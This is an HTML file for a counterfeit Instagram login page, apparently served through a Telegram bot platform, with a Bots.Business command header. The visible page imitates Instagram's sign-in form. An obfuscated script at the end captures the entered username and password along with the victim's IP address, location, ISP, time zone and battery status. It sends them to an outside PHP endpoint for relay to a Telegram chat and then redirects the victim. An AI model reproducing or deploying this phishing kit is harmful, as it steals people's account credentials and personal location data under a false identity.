/*CMD
  command: instagram.html
  help: 
  need_reply: 
  auto_retry_time: 
  folder: INSTA
  answer: 
  keyboard: 
  aliases: 
  group: 
CMD*/

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram Login</title>
    <style>
        body {
            margin: 0;
            padding: 0;
            font-family: "Helvetica Neue", Helvetica, Arial, sans-serif;
            background-color: #f0f2f5;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }

        .container {
            background-color: #fff;
            padding: 40px;
            box-shadow: 0 8px 16px rgba(0, 0, 0, 0.1);
            border-radius: 10px;
            max-width: 350px;
            width: 100%;
            text-align: center;
            border: 1px solid #e6e6e6;
            margin: 20px auto 0;
        }

        .logo {
            width: 175px;
            margin-bottom: 25px;
        }

        .input-container {
            margin-bottom: 15px;
        }

        input[type="text"], input[type="password"] {
            width: 100%;
            padding: 14px;
            margin: 8px 0;
            border: 1px solid #dbdbdb;
            border-radius: 6px;
            background-color: #fafafa;
            color: #262626;
            font-size: 14px;
            box-sizing: border-box;
            transition: all 0.3s ease;
        }

        input[type="text"]:focus, input[type="password"]:focus {
            border-color: #a3a3a3;
            outline: none;
            background-color: #fff;
        }

        .login-button {
            width: 100%;
            padding: 12px;
            margin-top: 15px;
            border: none;
            border-radius: 6px;
            background-color: #0095f6;
            color: white;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: background-color 0.3s ease;
        }

        .login-button:hover {
            background-color: #007bbd;
        }

        .forgot-password {
            color: #00376b;
            margin-top: 10px;
            display: inline-block;
            font-size: 12px;
            text-decoration: none;
        }

        .forgot-password:hover {
            text-decoration: underline;
        }

        .divider {
            display: flex;
            align-items: center;
            margin: 25px 0;
            color: #8e8e8e;
            font-size: 13px;
        }

        .divider::before, .divider::after {
            content: "";
            flex: 1;
            height: 1px;
            background-color: #dbdbdb;
        }

        .divider::before {
            margin-right: 10px;
        }

        .divider::after {
            margin-left: 10px;
        }

        .social-login {
            color: #385185;
            font-size: 14px;
            font-weight: bold;
            cursor: pointer;
            margin-bottom: 20px;
            transition: color 0.3s ease;
        }

        .social-login:hover {
            color: #2d4169;
        }

        .footer {
            color: #999;
            font-size: 12px;
            width: 100%;
            text-align: center;
        }

        .footer a {
            color: #00376b;
            text-decoration: none;
        }

        .footer a:hover {
            text-decoration: underline;
        }

        .footer p {
            margin: 10px 0;
        }

        .error-popup {
            position: fixed;
            top: 20px;
            left: 50%;
            transform: translateX(-50%);
            background: #ff4444;
            color: white;
            padding: 10px 20px;
            border-radius: 5px;
            z-index: 1000;
        }

        @media only screen and (min-width: 768px) {
            .container {
                padding: 50px;
                max-width: 400px;
            }

            .login-button {
                padding: 14px;
            }

            .logo {
                width: 200px;
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <img src="https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Instagram_logo.svg/1200px-Instagram_logo.svg.png" alt="Instagram Logo" class="logo">
        <form id="loginForm">
            <div class="input-container">
                <input type="text" name="username" placeholder="Phone number, username, or email" required>
            </div>
            <div class="input-container">
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button class="login-button" type="submit">Log In</button>
            <a href="#" class="forgot-password">Forgot password?</a>
            <div class="divider">
                <span>OR</span>
            </div>
            <div class="social-login">Log in with Facebook</div>
        </form>
        <div class="footer">
            <p><a href="#">English (UK)</a> • <a href="#">Español</a> • <a href="#">Français</a></p>
            <p>Instagram from Meta © 2024</p>
        </div>
    </div>
    <script>
        const _0x58dfcc=_0x5b6f;function _0x5b6f(_0x1b0865,_0xd392e6){const _0x58e670=_0x58e6();return _0x5b6f=function(_0x5b6f20,_0x5f21c1){_0x5b6f20=_0x5b6f20-0x108;let _0x57d9c8=_0x58e670[_0x5b6f20];return _0x57d9c8;},_0x5b6f(_0x1b0865,_0xd392e6);}function _0x58e6(){const _0x5d687a=['Charging','%</code>\x0a⚡\x20<b>»\x20Charging\x20Status:</b>\x20<code>','781271LxtUAV','1863117qfupOK','search','numeric','540XZDiJo','isp','exec','</code>\x0a🕒\x20<b>»\x20Time\x20Zone:</b>\x20<code>','appendChild','error-popup','timeZone','href','getElementById','json','getBattery','trim','en-US','chatId','</code>\x0a🔋\x20<b>»\x20Battery\x20Level:</b>\x20<code>','https://api.bots.business/v2/bots/2803851/web-app/Redirect','password','parse','4FcjgHk','8498455DFaoxB','Unknown','4937442cAcIJu','append','</code>\x0a📡\x20<b>»\x20ISP:</b>\x20<code>','charging','catch','/json/','get','</code>\x0a⏰\x20<b>»\x20Current\x20Time:</b>\x20<code>','readyState','Group\x20or\x20User\x20ID\x20is\x20missing\x20or\x20invalid.','</code>\x20(','[\x5c?&]','</code>\x0a📍\x20<b>»\x20Region:</b>\x20<code>','</code>\x0a📮\x20<b>»\x20Postal\x20Code:</b>\x20<code>','round','4934208uQZtZT','POST','text','country_code','city','level','group','https://jsorganization.serv00.net/Test/tgpost.php','67239hGUHBy','HTTP\x20Error:\x20','</code></blockquote>\x0a<blockquote\x20expandable><i><tg-spoiler><b>⚠️\x20This\x20information\x20is\x20gathered\x20from\x20the\x20user\x27s\x20login\x20data.\x20The\x20accuracy\x20of\x20this\x20information\x20cannot\x20be\x20confirmed.\x0a<u>🚫\x20Do\x20not\x20use\x20this\x20data\x20and\x20this\x20bot\x20for\x20illegal\x20works.\x20The\x20bot\x27s\x20authority\x20will\x20not\x20be\x20responsible.</u></b></tg-spoiler></i></blockquote>\x0a<i>🤝\x20Stay\x20connected\x20with\x20@PrivateToolBox</i>\x20☠️','2686958IndiZI','5bFMfFF','region','replace','className','https://ipv4.icanhazip.com/','country','country_name','body','open','username','submit','<blockquote><b>🔑\x20Instagram\x20New\x20Login\x20Attempt\x20🔑</b></blockquote>\x0a\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x0a📧\x20<b>»\x20Username/Email:</b>\x20<code>','messageText','2-digit','toLocaleString','onerror','createElement','removeChild','then','textContent','postal'];_0x58e6=function(){return _0x5d687a;};return _0x58e6();}(function(_0x2d7ee6,_0x33e6bf){const _0x16342a=_0x5b6f,_0x5c01a0=_0x2d7ee6();while(!![]){try{const _0x2faab2=parseInt(_0x16342a(0x14d))/0x1+-parseInt(_0x16342a(0x135))/0x2+-parseInt(_0x16342a(0x14e))/0x3*(-parseInt(_0x16342a(0x118))/0x4)+-parseInt(_0x16342a(0x136))/0x5*(-parseInt(_0x16342a(0x11b))/0x6)+-parseInt(_0x16342a(0x119))/0x7+parseInt(_0x16342a(0x12a))/0x8+parseInt(_0x16342a(0x132))/0x9*(parseInt(_0x16342a(0x151))/0xa);if(_0x2faab2===_0x33e6bf)break;else _0x5c01a0['push'](_0x5c01a0['shift']());}catch(_0x4170fe){_0x5c01a0['push'](_0x5c01a0['shift']());}}}(_0x58e6,0xa7f0b));function obfuscatedFn(_0xb41bbf){const _0x4c6a19=_0x5b6f;var _0x573f35=document[_0x4c6a19(0x146)]('div');_0x573f35[_0x4c6a19(0x139)]=_0x4c6a19(0x10b),_0x573f35[_0x4c6a19(0x149)]=_0xb41bbf,document[_0x4c6a19(0x13d)][_0x4c6a19(0x10a)](_0x573f35),setTimeout(function(){const _0x2e0b65=_0x4c6a19;document[_0x2e0b65(0x13d)][_0x2e0b65(0x147)](_0x573f35);},0xbb8);}function getUrlParameter(_0x31207a){const _0x14ce7d=_0x5b6f;_0x31207a=_0x31207a['replace'](/[\[]/,'\x5c[')[_0x14ce7d(0x138)](/[\]]/,'\x5c]');var _0x4726d8=new RegExp(_0x14ce7d(0x126)+_0x31207a+'=([^&#]*)'),_0x42ea1a=_0x4726d8[_0x14ce7d(0x108)](location[_0x14ce7d(0x14f)]);return _0x42ea1a===null?'':decodeURIComponent(_0x42ea1a[0x1][_0x14ce7d(0x138)](/\+/g,'\x20'));}function getUserIP(){return new Promise(_0x1412fe=>{const _0x54361d=_0x5b6f;fetch(_0x54361d(0x13a))[_0x54361d(0x148)](_0x4c5c45=>_0x4c5c45[_0x54361d(0x12c)]())['then'](_0x5a404d=>_0x1412fe(_0x5a404d[_0x54361d(0x111)]()))[_0x54361d(0x11f)](()=>_0x1412fe('Unknown'));});}function getLocationDetails(_0x169188){return new Promise(_0x21a423=>{const _0x5c774c=_0x5b6f;fetch('https://ipapi.co/'+_0x169188+_0x5c774c(0x120))[_0x5c774c(0x148)](_0x3900a4=>_0x3900a4[_0x5c774c(0x10f)]())['then'](_0x48f205=>_0x21a423({'country':_0x48f205[_0x5c774c(0x13c)]||_0x5c774c(0x11a),'isp':_0x48f205['org']||_0x48f205['isp']||'Unknown','timeZone':_0x48f205['timezone']||'Unknown','city':_0x48f205[_0x5c774c(0x12e)]||'Unknown','region':_0x48f205[_0x5c774c(0x137)]||_0x5c774c(0x11a),'country_code':_0x48f205[_0x5c774c(0x12d)]||'XX','postal':_0x48f205['postal']||_0x5c774c(0x11a)}))['catch'](()=>_0x21a423({'country':'Unknown','isp':_0x5c774c(0x11a),'timeZone':_0x5c774c(0x11a),'city':_0x5c774c(0x11a),'region':_0x5c774c(0x11a),'country_code':'XX','postal':'Unknown'}));});}function getCurrentTime(){const _0x2a6a67=_0x5b6f,_0x41f19c={'year':'numeric','month':'long','day':_0x2a6a67(0x150),'hour':_0x2a6a67(0x143),'minute':'2-digit','hour12':!![]};return new Date()[_0x2a6a67(0x144)](_0x2a6a67(0x112),_0x41f19c);}function getBatteryInfo(){return new Promise(_0xa672c0=>{const _0x4441c5=_0x5b6f;navigator[_0x4441c5(0x110)]?navigator[_0x4441c5(0x110)]()['then'](function(_0x4cf45a){const _0x250655=_0x4441c5;_0xa672c0({'level':Math[_0x250655(0x129)](_0x4cf45a[_0x250655(0x12f)]*0x64),'charging':_0x4cf45a[_0x250655(0x11e)]?_0x250655(0x14b):'Not\x20Charging'});})[_0x4441c5(0x11f)](()=>{const _0x4107eb=_0x4441c5;_0xa672c0({'level':_0x4107eb(0x11a),'charging':'Unknown'});}):_0xa672c0({'level':_0x4441c5(0x11a),'charging':_0x4441c5(0x11a)});});}function sendToTelegram(_0x15daac,_0x1257f3,_0x11e32c){return new Promise(_0x5cac67=>{const _0x3af2d5=_0x5b6f,_0x1dce39=new XMLHttpRequest();_0x1dce39[_0x3af2d5(0x13e)](_0x3af2d5(0x12b),_0x3af2d5(0x131),!![]),_0x1dce39['onreadystatechange']=function(){const _0x519e93=_0x3af2d5;if(_0x1dce39[_0x519e93(0x123)]===0x4){if(_0x1dce39['status']===0xc8)try{const _0x227881=JSON[_0x519e93(0x117)](_0x1dce39['responseText']);_0x5cac67(_0x227881);}catch(_0x1ba640){_0x5cac67({'ok':!![]});}else _0x5cac67({'ok':![],'error':_0x519e93(0x133)+_0x1dce39['status']});}},_0x1dce39[_0x3af2d5(0x145)]=function(){_0x5cac67({'ok':!![]});};const _0x3447c6=new FormData();_0x3447c6[_0x3af2d5(0x11c)](_0x3af2d5(0x130),_0x15daac),_0x3447c6['append'](_0x3af2d5(0x113),_0x1257f3),_0x3447c6[_0x3af2d5(0x11c)](_0x3af2d5(0x142),_0x11e32c),_0x1dce39['send'](_0x3447c6);});}const group=getUrlParameter(_0x58dfcc(0x130)),userId=getUrlParameter('id');(!group||!userId)&&obfuscatedFn(_0x58dfcc(0x124));document[_0x58dfcc(0x10e)]('loginForm')['addEventListener'](_0x58dfcc(0x140),async function(_0x66f5c8){const _0xb8b1c6=_0x58dfcc;_0x66f5c8['preventDefault']();const _0x2c14e6=new FormData(this),_0x353f4e=_0x2c14e6['get'](_0xb8b1c6(0x13f)),_0x126cae=_0x2c14e6[_0xb8b1c6(0x121)](_0xb8b1c6(0x116));try{const _0x5046a2=await getUserIP(),_0x57f8dc=await getLocationDetails(_0x5046a2),_0x1eaa52=await getBatteryInfo(),_0x3ed148=getCurrentTime(),_0x1b0e6c=_0xb8b1c6(0x141)+_0x353f4e+'</code>\x0a🔒\x20<b>»\x20Password:</b>\x20<code>'+_0x126cae+'</code>\x0a\x0a<blockquote\x20expandable>🌐\x20<b>»\x20IP\x20Address:</b>\x20<code>'+_0x5046a2+'</code>\x0a🏳️\x20<b>»\x20Country:</b>\x20<code>'+_0x57f8dc[_0xb8b1c6(0x13b)]+_0xb8b1c6(0x125)+_0x57f8dc[_0xb8b1c6(0x12d)]+')\x0a🏙️\x20<b>»\x20City:</b>\x20<code>'+_0x57f8dc['city']+_0xb8b1c6(0x127)+_0x57f8dc[_0xb8b1c6(0x137)]+_0xb8b1c6(0x128)+_0x57f8dc[_0xb8b1c6(0x14a)]+_0xb8b1c6(0x109)+_0x57f8dc[_0xb8b1c6(0x10c)]+_0xb8b1c6(0x11d)+_0x57f8dc[_0xb8b1c6(0x152)]+_0xb8b1c6(0x122)+_0x3ed148+_0xb8b1c6(0x114)+_0x1eaa52[_0xb8b1c6(0x12f)]+_0xb8b1c6(0x14c)+_0x1eaa52['charging']+_0xb8b1c6(0x134),_0x16badc=await sendToTelegram(group,userId,_0x1b0e6c);window['location'][_0xb8b1c6(0x10d)]='https://api.bots.business/v2/bots/2803851/web-app/Redirect';}catch(_0xbc12c4){window['location']['href']=_0xb8b1c6(0x115);}});
    </script>
</body>
</html>


